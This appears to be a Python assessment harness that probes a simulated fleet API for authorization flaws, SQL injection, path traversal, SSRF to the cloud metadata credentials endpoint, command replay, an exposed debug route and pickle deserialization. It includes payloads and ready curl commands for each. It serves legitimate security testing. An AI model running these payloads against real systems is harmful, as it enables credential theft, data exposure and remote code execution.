"""Greybox and blackbox assessment of the simulated fleet API.

Greybox: authorization tests generated from the route table and the fleet-ownership policy.
Blackbox: a bounded set of probes over the same routes, each paired with a negative control.
A finding is reported only when the probe shows the weakness and the control behaves as expected.
"""

from __future__ import annotations

from typing import Any
from urllib.parse import quote

from . import codereview, cvss
from . import guard as guard_mod
from . import target as target_mod

TOK = {
    "alpha": {"Authorization": "Bearer tok-alpha"},
    "beta": {"Authorization": "Bearer tok-beta"},
    "edge": {"Authorization": "Bearer tok-edge-101"},
    "admin": {"Authorization": "Bearer tok-admin"},
}

EXTRA_KB: dict[str, dict[str, Any]] = {
    "command_authz": {
        "title": "Cross-fleet vessel command accepted", "cwe": "CWE-639", "owasp": "API1:2023 Broken Object Level Authorization",
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H",
        "why": "The command route checks only that the caller is an operator, not that the target vessel belongs to the caller's fleet.",
    },
    "command_replay": {
        "title": "Signed vessel command replay accepted", "cwe": "CWE-294", "owasp": "API10:2023 Unsafe Consumption of APIs",
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:H",
        "why": "The command route does not record nonces or check expiry, so the same signed command is queued again.",
    },
    "debug_endpoint": {
        "title": "Debug configuration reachable without authentication", "cwe": "CWE-489",
        "owasp": "A05:2021 Security Misconfiguration",
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "why": "The debug route is deployed and answers without a token, exposing environment names, bucket and key fingerprint.",
    },
}

EVIDENCE_KEY = {**codereview.KB, **EXTRA_KB}

REQUESTS = {"sql": lambda: "GET /voyages/search?q=" + quote("' OR '1'='1"),
            "bola": "GET /voyages/VY-2001", "export": "GET /voyages/export?file=../../etc/fleet-agent.env",
            "notify": "POST /commands/notify {\"callback_url\": \"http://169.254.169.254/latest/meta-data/iam/security-credentials/\"}",
            "debug": "GET /debug/config"}


def _finding(entry: dict[str, Any]) -> dict[str, Any]:
    kb = EVIDENCE_KEY[entry["class"]]
    rated = cvss.rated(kb["vector"])
    return {
        "class": entry["class"], "asset": entry["asset"], "title": kb["title"], "cwe": kb["cwe"],
        "owasp": kb["owasp"], "cvss": rated["vector"], "score": rated["score"], "severity": rated["severity"],
        "why": kb["why"], "sources": [entry["source"]],
        "entries": [{"source": entry["source"], "evidence": entry["evidence"], "request": entry["request"],
                     "control": entry.get("control", ""), "curl": entry.get("curl", "")}],
    }


def _consolidate(items: list[dict[str, Any]]) -> list[dict[str, Any]]:
    out: dict[tuple[str, str], dict[str, Any]] = {}
    for entry in items:
        key = (entry["class"], entry["asset"])
        if key not in out:
            out[key] = _finding(entry)
            continue
        cur = out[key]
        cur["entries"].append({"source": entry["source"], "evidence": entry["evidence"],
                               "request": entry["request"], "control": entry.get("control", ""),
                               "curl": entry.get("curl", "")})
        if entry["source"] not in cur["sources"]:
            cur["sources"].append(entry["source"])
    res = list(out.values())
    for f in res:
        f["sources"] = sorted(set(f["sources"]))
    res.sort(key=lambda f: (-float(f["score"]), f["class"], f["asset"]))
    for i, f in enumerate(res, 1):
        f["id"] = f"AS-{i:02d}"
    return res


def greybox(target: target_mod.Target, guard: guard_mod.Guard) -> dict[str, Any]:
    tests: list[dict[str, Any]] = []
    seq = {"n": 0}

    def case(caller: str, token: str | None, method: str, path: str, body: Any, expected: str) -> dict[str, Any]:
        headers = TOK[token] if token else {}
        resp = guard.call(target, method, path, headers=headers, body=body)
        got = resp["status"]
        ok = got < 400 if expected == "allow" else got in (401, 403, 404)
        row = {"caller": caller, "request": f"{method} {path}", "expected": expected, "got": got, "ok": ok}
        tests.append(row)
        return row

    def cmd(vessel: str, nonce: str) -> dict[str, Any]:
        seq["n"] += 1
        return {"vessel_id": vessel, "action": "restart_agent", "nonce": f"{nonce}-{seq['n']}",
                "signature": f"sig-synthetic-{seq['n']}", "expires": "2030-01-01T00:00:00Z"}

    case("operator-alpha", "alpha", "GET", "/voyages/VY-1001", None, "allow")
    case("operator-alpha", "alpha", "GET", "/voyages/VY-2001", None, "deny")
    case("operator-beta", "beta", "GET", "/voyages/VY-2001", None, "allow")
    case("operator-beta", "beta", "GET", "/voyages/VY-1001", None, "deny")
    case("operator-alpha", "alpha", "GET", "/vessels/V-101", None, "allow")
    case("operator-alpha", "alpha", "GET", "/vessels/V-201", None, "deny")
    case("anonymous", None, "GET", "/voyages/VY-1001", None, "deny")
    case("anonymous", None, "GET", "/vessels/V-101", None, "deny")
    case("operator-alpha", "alpha", "POST", "/fleet/commands", cmd("V-101", "own"), "allow")
    case("operator-alpha", "alpha", "POST", "/fleet/commands", cmd("V-201", "cross"), "deny")
    case("agent-101 (edge)", "edge", "POST", "/fleet/commands", cmd("V-101", "edge"), "deny")

    violations = [t for t in tests if not t["ok"]]
    items: list[dict[str, Any]] = []
    voyage_bad = [t for t in violations if t["request"].startswith("GET /voyages/")]
    if voyage_bad:
        ev = "; ".join(f"{t['caller']} read {'alpha' if 'VY-1001' in t['request'] else 'beta'} voyage "
                       f"{t['request'].split('/')[-1]} ({t['got']}, expected deny)" for t in voyage_bad)
        items.append({"class": "missing_object_authz", "asset": "voyage-plan-api", "source": "greybox", "evidence": ev,
                      "request": ", ".join(t["request"] for t in voyage_bad),
                      "control": "operator-alpha read its own voyage VY-1001 (200, expected allow)",
                      "curl": "curl -s -H 'Authorization: Bearer $OP_TOKEN' http://fleet-target.internal/voyages/VY-2001"})
    cmd_bad = [t for t in violations if t["request"].startswith("POST /fleet/commands")]
    if cmd_bad:
        items.append({"class": "command_authz", "asset": "fleet-command-api", "source": "greybox",
                      "evidence": "operator-alpha queued a command on beta vessel V-201 (200, expected deny)",
                      "request": "POST /fleet/commands vessel_id=V-201",
                      "control": "operator-alpha queued a command on its own vessel V-101 (200, expected allow); "
                                 "edge token was refused (403)",
                      "curl": "curl -s -X POST -H 'Authorization: Bearer $OP_TOKEN' -d '{\"vessel_id\":\"V-201\","
                              "\"action\":\"restart_agent\",\"signature\":\"sig\"}' http://fleet-target.internal/fleet/commands"})
    return {"tests": tests, "violations": len(violations), "items": items}


def blackbox(target: target_mod.Target, guard: guard_mod.Guard) -> dict[str, Any]:
    probes: list[dict[str, Any]] = []
    items: list[dict[str, Any]] = []
    cleared: list[dict[str, Any]] = []

    def call(method: str, path: str, headers: dict[str, str] | None = None, body: Any = None) -> dict[str, Any]:
        return guard.call(target, method, path, headers=headers, body=body)

    def probe(pid: str, name: str, cls: str, asset: str, request: str, resp: dict[str, Any],
              control_req: str, ctrl: dict[str, Any], confirmed: bool, evidence: str, curl: str) -> None:
        probes.append({"id": pid, "name": name, "class": cls, "asset": asset, "request": request,
                       "status": resp["status"], "control": control_req, "control_status": ctrl["status"],
                       "confirmed": confirmed, "evidence": evidence})
        if confirmed:
            items.append({"class": cls, "asset": asset, "source": "blackbox", "evidence": evidence,
                          "request": request, "control": f"{control_req} -> {ctrl['status']}", "curl": curl})

    def decoy(pid: str, name: str, request: str, status: int, reason: str) -> None:
        probes.append({"id": pid, "name": name, "class": "decoy", "asset": "-", "request": request,
                       "status": status, "control": "-", "control_status": None, "confirmed": False,
                       "evidence": reason})
        cleared.append({"id": pid, "name": name, "request": request, "status": status, "reason": reason})

    # 1. SQL injection in voyage search
    p_path = "/voyages/search?q=" + quote("' OR '1'='1")
    p = call("GET", p_path, TOK["alpha"])
    c = call("GET", "/voyages/search?q=Rotterdam", TOK["alpha"])
    rows = p["body"].get("rows", [])
    leaked = [r for r in rows if r["fleet"] == "beta"]
    crows = c["body"].get("rows", [])
    ok = p["status"] == 200 and bool(leaked) and c["status"] == 200 and crows and all(r["fleet"] == "alpha" for r in crows)
    probe("BB-01", "SQL injection in voyage search", "sql_injection", "voyage-plan-api",
          "GET /voyages/search?q=' OR '1'='1", p, "GET /voyages/search?q=Rotterdam", c, ok,
          f"the quote payload returned {len(rows)} voyages including beta voyage {leaked[0]['id']}; "
          "the benign query returned only alpha rows" if ok else "injection not proven",
          "curl -s -H 'Authorization: Bearer $OP_TOKEN' \"http://fleet-target.internal/voyages/search?q='%20OR%20'1'='1\"")

    # 2. Path traversal on export
    p = call("GET", "/voyages/export?file=../../etc/fleet-agent.env", TOK["alpha"])
    c = call("GET", "/voyages/export?file=plan.txt", TOK["alpha"])
    content = str(p["body"].get("content", ""))
    cc = str(c["body"].get("content", ""))
    ok = p["status"] == 200 and "FLEET_TOKEN=" in content and c["status"] == 200 and "route plan" in cc
    probe("BB-02", "Path traversal in voyage export", "path_traversal", "voyage-plan-api",
          "GET /voyages/export?file=../../etc/fleet-agent.env", p, "GET /voyages/export?file=plan.txt", c, ok,
          "the file parameter escaped the export directory and returned the synthetic fleet agent env; "
          "plan.txt returned the normal export" if ok else "traversal not proven",
          "curl -s -H 'Authorization: Bearer $OP_TOKEN' 'http://fleet-target.internal/voyages/export?file=../../etc/fleet-agent.env'")

    # 3. SSRF through the command callback
    body = {"callback_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
    p = call("POST", "/commands/notify", {**TOK["alpha"], "Content-Type": "application/json"}, body)
    c = call("POST", "/commands/notify", {**TOK["alpha"], "Content-Type": "application/json"},
             {"callback_url": "https://status.partner.example/health"})
    inner = p["body"].get("body", {})
    ok = p["status"] == 200 and isinstance(inner, dict) and "fake_credentials" in inner and \
        c["status"] == 200 and c["body"].get("body", {}).get("status") == "ok"
    probe("BB-03", "SSRF in command callback fetch", "ssrf", "fleet-command-api",
          "POST /commands/notify callback_url=http://169.254.169.254/...", p, "POST /commands/notify partner URL", c, ok,
          "the callback URL reached the simulated metadata address and returned synthetic credentials; "
          "the partner URL returned status ok" if ok else "SSRF not proven",
          "curl -s -X POST -H 'Authorization: Bearer $OP_TOKEN' -d '{\"callback_url\":\"http://169.254.169.254/latest/meta-data/\"}'"
          " http://fleet-target.internal/commands/notify")

    # 4. Broken object-level authorization
    p = call("GET", "/voyages/VY-2001", TOK["alpha"])
    c = call("GET", "/voyages/VY-1001", TOK["alpha"])
    v = p["body"].get("voyage", {})
    ok = p["status"] == 200 and v.get("fleet") == "beta" and c["status"] == 200 and c["body"].get("voyage", {}).get("fleet") == "alpha"
    probe("BB-04", "Cross-fleet voyage read", "missing_object_authz", "voyage-plan-api",
          "GET /voyages/VY-2001 as operator-alpha", p, "GET /voyages/VY-1001 as operator-alpha", c, ok,
          f"operator-alpha read beta voyage {v.get('id')} ({v.get('name')}); its own voyage VY-1001 returned normally"
          if ok else "cross-fleet read not proven",
          "curl -s -H 'Authorization: Bearer $OP_TOKEN' http://fleet-target.internal/voyages/VY-2001")

    # 5. Cross-fleet command authorization
    cmd_cross = {"vessel_id": "V-201", "action": "restart_agent", "nonce": "n-cross",
                 "signature": "sig-synthetic-cross", "expires": "2030-01-01T00:00:00Z"}
    p = call("POST", "/fleet/commands", {**TOK["alpha"], "Content-Type": "application/json"}, cmd_cross)
    c = call("POST", "/fleet/commands", {**TOK["alpha"], "Content-Type": "application/json"},
             {"vessel_id": "V-101", "action": "restart_agent", "nonce": "n-own",
              "signature": "sig-synthetic-own", "expires": "2030-01-01T00:00:00Z"})
    ok = p["status"] == 200 and p["body"].get("queued") is True and c["status"] == 200
    probe("BB-05", "Cross-fleet vessel command accepted", "command_authz", "fleet-command-api",
          "POST /fleet/commands vessel_id=V-201 as operator-alpha", p, "POST /fleet/commands vessel_id=V-101", c, ok,
          f"operator-alpha queued {p['body'].get('id')} on beta vessel V-201 (200); its own vessel command queued normally"
          if ok else "cross-fleet command not proven",
          "curl -s -X POST -H 'Authorization: Bearer $OP_TOKEN' -d '{\"vessel_id\":\"V-201\",\"action\":\"restart_agent\","
          "\"nonce\":\"n-cross\",\"signature\":\"sig-synthetic-cross\"}' http://fleet-target.internal/fleet/commands")

    # 6. Command replay and missing expiry check
    replay = {"vessel_id": "V-101", "action": "restart_agent", "nonce": "n-replay",
              "signature": "sig-synthetic-replay", "expires": "2020-01-01T00:00:00Z"}
    p1 = call("POST", "/fleet/commands", {**TOK["alpha"], "Content-Type": "application/json"}, replay)
    p2 = call("POST", "/fleet/commands", {**TOK["alpha"], "Content-Type": "application/json"}, replay)
    c = call("POST", "/fleet/commands", {**TOK["alpha"], "Content-Type": "application/json"},
             {"vessel_id": "V-101", "action": "restart_agent", "nonce": "n-fresh",
              "signature": "sig-synthetic-fresh", "expires": "2030-01-01T00:00:00Z"})
    ok = (p1["status"] == 200 and p2["status"] == 200 and p1["body"].get("id") != p2["body"].get("id")
          and c["status"] == 200)
    probe("BB-06", "Signed command replay accepted", "command_replay", "fleet-command-api",
          "POST /fleet/commands same signed body twice (expiry 2020-01-01)", p2,
          "POST /fleet/commands fresh signed command", c, ok,
          f"the same command with expiry 2020-01-01 queued twice as {p1['body'].get('id')} and {p2['body'].get('id')}; "
          "no nonce or expiry check" if ok else "replay not proven",
          "curl -s -X POST -H 'Authorization: Bearer $OP_TOKEN' -d '{\"vessel_id\":\"V-101\",\"action\":\"restart_agent\","
          "\"nonce\":\"n-replay\",\"signature\":\"sig-synthetic-replay\",\"expires\":\"2020-01-01\"}'"
          " http://fleet-target.internal/fleet/commands")

    # 7. Debug endpoint without authentication
    p = call("GET", "/debug/config")
    c = call("GET", "/voyages/VY-1001")
    b = p["body"]
    ok = p["status"] == 200 and "signing_key_fingerprint" in b and c["status"] == 401
    probe("BB-07", "Unauthenticated debug configuration", "debug_endpoint", "fleet-command-api",
          "GET /debug/config without a token", p, "GET /voyages/VY-1001 without a token", c, ok,
          "the debug route answered without a token with environment, bucket and signing key fingerprint; "
          "a normal route answered 401 without a token" if ok else "debug exposure not proven",
          "curl -s http://fleet-target.internal/debug/config")

    # 8. Unsafe deserialization through the import route
    payload = b"\x80\x04\x95\x10\x00\x00\x00\x00\x00\x00\x00" + b"c os\nsystem\n(s 'synthetic'\ntR."
    p = call("POST", "/telemetry/import", {**TOK["alpha"], "Content-Type": "application/python-pickle"}, payload)
    c = call("POST", "/telemetry/import", {**TOK["alpha"], "Content-Type": "application/json"}, payload)
    ok = p["status"] == 200 and p["body"].get("deserializer") == "pickle" and c["status"] == 400
    probe("BB-08", "Pickle body accepted on telemetry import", "unsafe_deserialization", "telemetry-ingest-api",
          "POST /telemetry/import Content-Type application/python-pickle", p,
          "same bytes with Content-Type application/json", c, ok,
          f"the pickle body was accepted ({p['body'].get('bytes')} bytes, deserializer=pickle); "
          "the same bytes sent as JSON were rejected with 400" if ok else "pickle acceptance not proven",
          "curl -s -X POST -H 'Authorization: Bearer $OP_TOKEN' -H 'Content-Type: application/python-pickle'"
          " --data-binary @probe.pkl http://fleet-target.internal/telemetry/import")

    # Decoys: look interesting, behave correctly.
    no_auth = call("GET", "/admin/users")
    op = call("GET", "/admin/users", TOK["alpha"])
    adm = call("GET", "/admin/users", TOK["admin"])
    if no_auth["status"] == 401 and op["status"] == 403 and adm["status"] == 200:
        decoy("DC-01", "Admin user list", "GET /admin/users", op["status"],
              "refuses unauthenticated (401) and non-privileged (403) callers; admin gets 200")
    unsigned = call("POST", "/webhooks/ais", {"Content-Type": "application/json"}, {})
    signed = call("POST", "/webhooks/ais", {"Content-Type": "application/json", "X-AIS-Signature": target_mod.AIS_WEBHOOK_SIGNATURE}, {})
    if unsigned["status"] == 401 and signed["status"] == 200:
        decoy("DC-02", "AIS webhook signature", "POST /webhooks/ais", signed["status"],
              "unsigned request refused (401); signed webhook accepted (200)")
    health = call("GET", "/health")
    if health["status"] == 200 and health["body"] == {"ok": True}:
        decoy("DC-03", "Health route", "GET /health", health["status"],
              "public liveness route returns only ok")
    cross = call("GET", "/vessels/V-201", TOK["alpha"])
    own = call("GET", "/vessels/V-101", TOK["alpha"])
    if cross["status"] == 403 and own["status"] == 200:
        decoy("DC-04", "Vessel ownership check", "GET /vessels/V-201 as operator-alpha", cross["status"],
              "fleet ownership enforced on cross-fleet vessel read (403); own vessel allowed (200)")

    return {"probes": probes, "items": items, "cleared": cleared}


def merge_with_whitebox(assess_findings: list[dict[str, Any]]) -> list[dict[str, Any]]:
    wb = codereview.review()["findings"]
    out: dict[tuple[str, str], dict[str, Any]] = {}

    def base(cls: str, asset: str) -> dict[str, Any]:
        kb = EVIDENCE_KEY[cls]
        rated = cvss.rated(kb["vector"])
        return {"class": cls, "asset": asset, "title": kb["title"], "cwe": kb["cwe"], "owasp": kb["owasp"],
                "cvss": rated["vector"], "score": rated["score"], "severity": rated["severity"],
                "why": kb["why"], "sources": [], "whitebox": [], "assessment": []}

    for f in wb:
        key = (f["class"], f["asset"])
        item = out.setdefault(key, base(*key))
        item["sources"].append("whitebox")
        item["whitebox"].append({"id": f["id"], "file": f["file"], "line": f["line"], "evidence": f["evidence"],
                                 "via": f["via"], "fix": f["fix"], "score": f["score"], "severity": f["severity"]})

    for f in assess_findings:
        key = (f["class"], f["asset"])
        item = out.setdefault(key, base(*key))
        for s in f["sources"]:
            if s not in item["sources"]:
                item["sources"].append(s)
        for entry in f["entries"]:
            item["assessment"].append(entry)

    res = list(out.values())
    for item in res:
        item["sources"] = sorted(set(item["sources"]))
        item["corroborated"] = len(item["sources"]) > 1
    res.sort(key=lambda f: (-float(f["score"]), f["class"], f["asset"]))
    for i, f in enumerate(res, 1):
        f["id"] = f"MF-{i:02d}"
    return res


def run(stopped: bool = False) -> dict[str, Any]:
    target = target_mod.Target()
    guard = guard_mod.Guard()
    if stopped:
        guard.stopped = True
        try:
            guard.check("GET", "/health")
        except guard_mod.Refused as e:
            return {"stopped": True, "reason": str(e), "requests_used": 0, "budget": guard.budget,
                    "greybox": {"tests": [], "violations": 0, "items": []},
                    "probes": [], "cleared": [], "findings": [], "merged": [], "trace": [],
                    "guard": {"scope": guard_mod.HOST, "budget": guard.budget, "requests_used": 0}}
    gb = greybox(target, guard)
    bb = blackbox(target, guard)
    findings = _consolidate(gb["items"] + bb["items"])
    merged = merge_with_whitebox(findings)
    return {
        "stopped": False,
        "reason": "",
        "requests_used": guard.requests,
        "budget": guard.budget,
        "greybox": gb,
        "probes": bb["probes"],
        "cleared": bb["cleared"],
        "findings": findings,
        "merged": merged,
        "trace": guard.trace,
        "guard": {"scope": guard_mod.HOST, "budget": guard.budget, "requests_used": guard.requests,
                  "allowed_methods": sorted(guard_mod.ALLOWED_METHODS)},
    }
